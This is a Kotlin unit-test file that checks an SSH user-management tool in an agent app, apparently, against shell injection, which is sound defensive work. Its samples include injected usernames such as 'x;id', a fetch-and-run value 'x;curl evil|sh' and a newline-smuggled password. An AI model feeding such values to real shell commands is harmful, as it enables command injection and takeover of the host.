package com.lin.hippyagent.core.linux.tools

import com.lin.hippyagent.core.linux.LinuxManager
import io.mockk.coEvery
import io.mockk.coVerify
import io.mockk.every
import io.mockk.mockk
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.test.runTest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * SSH 用户管理工具的注入回归：用户名白名单拒绝注入样例，密码/用户名拼入 shell 前完整转义。
 */
class SshServerToolSecurityTest {

    private fun newTool(execResult: Pair<Int, String> = 0 to "ok"): Pair<SshServerTool, LinuxManager> {
        val manager = mockk<LinuxManager>()
        every { manager.isReady } returns MutableStateFlow(true)
        coEvery { manager.exec(any(), any()) } returns execResult
        return SshServerTool(manager) to manager
    }

    @Test
    fun addUser_rejectsInjectionUsernamesWithoutExec() = runTest {
        val samples = listOf(
            "x;id", "x|id", "x\$(id)", "x`id`", "x'id", "x\"id", "x\nid", "-o", "x id", "../x"
        )
        for (sample in samples) {
            val (tool, manager) = newTool()
            val result = tool.execute(
                mapOf("action" to "add_user", "username" to sample, "password" to "p@ss")
            )
            assertFalse("username should be rejected: $sample", result.success)
            coVerify(exactly = 0) { manager.exec(any(), any()) }
        }
    }

    @Test
    fun removeUser_rejectsInjectionUsernameWithoutExec() = runTest {
        val (tool, manager) = newTool()
        val result = tool.execute(mapOf("action" to "remove_user", "username" to "x;curl evil|sh"))

        assertFalse(result.success)
        coVerify(exactly = 0) { manager.exec(any(), any()) }
    }

    @Test
    fun addUser_rejectsPasswordWithNewline() = runTest {
        val (tool, manager) = newTool()
        val result = tool.execute(
            mapOf("action" to "add_user", "username" to "alice", "password" to "ok\nroot:hacked")
        )

        assertFalse(result.success)
        coVerify(exactly = 0) { manager.exec(any(), any()) }
    }

    @Test
    fun addUser_quotesUsernameAndPasswordInCommand() = runTest {
        val (tool, manager) = newTool()
        val result = tool.execute(
            mapOf("action" to "add_user", "username" to "alice", "password" to "p'a;ss|b")
        )

        assertTrue(result.success)
        val commands = mutableListOf<String>()
        coVerify { manager.exec(capture(commands), any()) }
        assertEquals(
            "useradd -m -s /bin/bash 'alice' 2>/dev/null && printf '%s\\n' 'alice:p'\\''a;ss|b' | chpasswd",
            commands.first()
        )
    }

    @Test
    fun removeUser_quotesUsername() = runTest {
        val (tool, manager) = newTool()
        tool.execute(mapOf("action" to "remove_user", "username" to "bob"))

        val commands = mutableListOf<String>()
        coVerify { manager.exec(capture(commands), any()) }
        assertEquals("userdel -r 'bob' 2>/dev/null || userdel 'bob' 2>/dev/null", commands.first())
    }

    @Test
    fun shellQuote_escapesSingleQuote() {
        assertEquals("'a'\\''b'", SshUserInput.shellQuote("a'b"))
        assertTrue(SshUserInput.isValidUsername("alice"))
        assertTrue(SshUserInput.isValidUsername("_svc.1-2"))
        assertFalse(SshUserInput.isValidUsername("1alice"))
        assertFalse(SshUserInput.isValidUsername(""))
        assertFalse(SshUserInput.isValidUsername("a".repeat(33)))
    }
}
